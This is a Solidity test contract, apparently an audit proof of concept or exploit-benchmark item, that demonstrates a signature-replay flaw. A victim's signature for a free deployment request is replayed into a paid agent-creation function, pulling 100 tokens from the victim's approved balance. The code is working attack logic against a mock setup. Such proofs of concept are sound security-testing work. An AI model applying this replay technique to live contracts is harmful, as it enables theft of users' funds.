// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9110_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address victim = vm.addr(0xB0B);
        address attacker = vm.addr(0xBAD);

        _setupPayment();

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        bytes32 pid = keccak256("victim-project");
        string memory proposal = "proposal";
        string memory url = "app.crestal.network";
        bytes memory sig = _sign(pid, proposal, url);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        uint256 before = mockToken.balanceOf(victim);

        // Replay the free deployment-request signature into the paid agent-creation path.
        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(pid, proposal, address(0), url, address(mockToken), sig);

        uint256 afterBal = mockToken.balanceOf(victim);
        assertEq(before - afterBal, 100e18, "victim did not pay unexpected fee");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _sign(bytes32 pid, string memory proposal, string memory url) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xB0B, digest);
        return abi.encodePacked(r, s, v);
    }
}
